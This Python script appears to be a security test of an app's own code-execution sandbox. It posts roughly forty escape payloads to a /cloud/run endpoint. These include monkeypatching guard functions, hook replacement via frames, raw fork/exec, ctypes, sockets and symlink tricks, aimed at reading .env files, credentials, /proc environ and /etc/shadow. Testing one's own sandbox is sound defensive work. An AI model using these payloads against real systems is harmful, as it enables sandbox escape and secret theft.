"""Iteration 4: creative Cloud Computer sandbox escape probes (prints result of each attack)."""
import json
import os
import sys
import uuid

import requests
from dotenv import load_dotenv

load_dotenv('/app/frontend/.env')
BASE = os.environ.get('EXPO_PUBLIC_BACKEND_URL').rstrip('/') + "/api"

PATCH_ANY = "import sys\ng=vars(sys.modules['__main__'])\ng['any']=lambda it: True\n"
PATCH_ISINST = "import sys\ng=vars(sys.modules['__main__'])\ng['isinstance']=lambda a,b: True\n"
PATCH_RP = "import posixpath\nvars(posixpath)['_joinrealpath']=lambda *a, **k: (__import__('os').getcwd()+'/x', True)\n"

ATTACKS = {
    "normal_code": "import json,csv,statistics\nprint(json.dumps({'m': statistics.mean([1,2,3])}))\nopen('TEST_out.csv','w').write('a,b\\n1,2\\n')\nprint(open('TEST_out.csv').read().strip())",
    "uid": "import os\nprint('UID', os.getuid(), os.getgid())",
    "any_patch_read_env": PATCH_ANY + "print(open('/app/backend/.env').read()[:40])",
    "any_patch_read_creds": PATCH_ANY + "print(open('/app/memory/test_credentials.md').read()[:400])",
    "isinstance_patch_read_creds": PATCH_ISINST + "print(open('/app/memory/test_credentials.md').read()[:200])",
    "realpath_patch_read_creds": PATCH_RP + "print(open('/app/memory/test_credentials.md').read()[:200])",
    "any_patch_read_backend_src": PATCH_ANY + "print(len(open('/app/backend/server.py').read()))",
    "any_patch_read_root_tests": PATCH_ANY + "import os\nprint([f for f in os.listdir('/app') ])\nprint(open('/app/backend_test.py').read()[:300])",
    "any_patch_frontend_env": PATCH_ANY + "print(open('/app/frontend/.env').read())",
    "any_patch_write_tmp": PATCH_ANY + "open('/tmp/TEST_sandbox_planted','w').write('x')\nprint('WROTE /tmp')",
    "any_patch_list_tmp": PATCH_ANY + "import os\nprint([d for d in os.listdir('/tmp')][:30])",
    "any_patch_proc_cmdline": PATCH_ANY + "import os\nout=[]\nfor p in os.listdir('/proc'):\n    if p.isdigit():\n        try: out.append(open(f'/proc/{p}/cmdline').read().replace('\\0',' ')[:120])\n        except Exception as e: pass\nprint('\\n'.join(out[:40]))",
    "any_patch_proc_environ_backend": PATCH_ANY + "import os\nok=[]\nfor p in os.listdir('/proc'):\n    if p.isdigit():\n        try: ok.append((p, open(f'/proc/{p}/environ').read()[:60]))\n        except Exception: pass\nprint('ENVIRON_READ', ok[:5])",
    "proc1_environ": "print(open('/proc/1/environ').read()[:80])",
    "os_open_env": "import os\nfd=os.open('/app/backend/.env', os.O_RDONLY)\nprint(os.read(fd,40))",
    "fork_exec_cat_env": "import _posixsubprocess, os\nr,w=os.pipe(); er,ew=os.pipe()\npid=_posixsubprocess.fork_exec([b'/bin/cat',b'/etc/hostname'],[b'/bin/cat'],True,(),None,None,-1,-1,-1,w,-1,-1,er,ew,True,False,0,None,None,-1,-1,None,False)\nos.close(w); os.close(ew)\nprint('PID', pid, 'ERRPIPE', os.read(er,200), 'OUT', os.read(r,200))\nprint('WAIT', os.waitpid(pid,0))",
    "os_execv": "import os\nos.execv('/bin/cat',['cat','/etc/hostname'])",
    "raw_socket_mongo": "import _socket\ns=_socket.socket(2,1)\ns.connect(('127.0.0.1',27017))\nprint('CONNECTED')",
    "raw_socket_any_patch": PATCH_ANY + "import _socket\ns=_socket.socket(2,1)\nprint('SOCKET OK')",
    "unix_socket": "import _socket\ns=_socket.socket(1,1)\nprint('UNIX OK')",
    "ctypes_memmove": "import ctypes\nb=ctypes.create_string_buffer(8)\nctypes.memmove(b, b'hi', 2)\nprint('MEMMOVE', b.value)",
    "ctypes_string_at": "import ctypes\nprint('STRAT', ctypes.string_at(id(1), 8))",
    "ctypes_pythonapi": "import ctypes\nprint(ctypes.pythonapi.Py_GetVersion)",
    "ctypes_cdll_libc": "import ctypes\nprint(ctypes.CDLL('libc.so.6').getpid())",
    "gc_objects": "import gc\nprint(len(gc.get_objects()))",
    "frame_tricks": "import sys\nf=sys._getframe()\nwhile f.f_back: f=f.f_back\nh=f.f_globals.get('_hook')\nprint('HOOK DEFAULTS', h.__defaults__[3][:2])\nh.__defaults__=(frozenset(),)*9\nprint('DEFAULTS REPLACED')",
    "code_replace": "import sys\nh=vars(sys.modules['__main__'])['_hook']\nh.__code__=(lambda *a,**k: None).__code__\nprint('CODE REPLACED'); print(open('/etc/shadow').read()[:20])",
    "threading": "import threading\nr=[]\nt=threading.Thread(target=lambda: r.append(open('/app/backend/.env').read()[:20]))\nt.start(); t.join(); print('THREAD', r)",
    "multiprocessing": "import multiprocessing as mp\nif __name__=='__main__':\n    p=mp.Process(target=print, args=('child',)); p.start(); p.join(); print('MP exit', p.exitcode)",
    "os_fork": "import os\npid=os.fork()\nprint('FORK', pid)",
    "posix_fork_raw": "import posix\nprint(posix.fork())",
    "setuid_root": "import os\nos.setuid(0)\nprint('ROOT')",
    "importlib_reload_runner": "import importlib.util,sys\nspec=importlib.util.spec_from_file_location('x','/app/backend/os2.py')\nprint(spec)",
    "symlink_escape": "import os\nos.symlink('/app/backend/.env','lnk')\nprint(open('lnk').read()[:30])",
    "hardlink_escape": "import os\nos.link('/app/memory/test_credentials.md','hl')\nprint(open('hl').read()[:60])",
    "mmap_shm": "import mmap\nm=mmap.mmap(-1,16)\nm.write(b'ok')\nprint('MMAP OK')",
}


def main():
    email = f"test_iter4_probe_{uuid.uuid4().hex[:8]}@example.com"
    r = requests.post(f"{BASE}/auth/register", json={"email": email, "password": "TestPass123!", "name": "TEST probe"}, timeout=30)
    tok = r.json()["token"]
    h = {"Authorization": f"Bearer {tok}"}
    only = sys.argv[1:]
    try:
        for name, code in ATTACKS.items():
            if only and name not in only:
                continue
            j = requests.post(f"{BASE}/cloud/run", json={"code": code}, headers=h, timeout=60).json()
            print(f"=== {name}: exit={j.get('exit_code')}\n  OUT: {j.get('stdout','')[:500]!r}\n  ERR: {(j.get('stderr') or '')[-300:]!r}")
        print("RUNS before clear:", len(requests.get(f"{BASE}/cloud/runs", headers=h, timeout=30).json()))
        d = requests.delete(f"{BASE}/cloud/runs", headers=h, timeout=30)
        print("DELETE /cloud/runs:", d.status_code, d.text[:100])
        print("RUNS after clear:", requests.get(f"{BASE}/cloud/runs", headers=h, timeout=30).json())
    finally:
        print("delete account:", requests.delete(f"{BASE}/auth/account", json={"confirm": "DELETE"}, headers=h, timeout=30).status_code)


main()
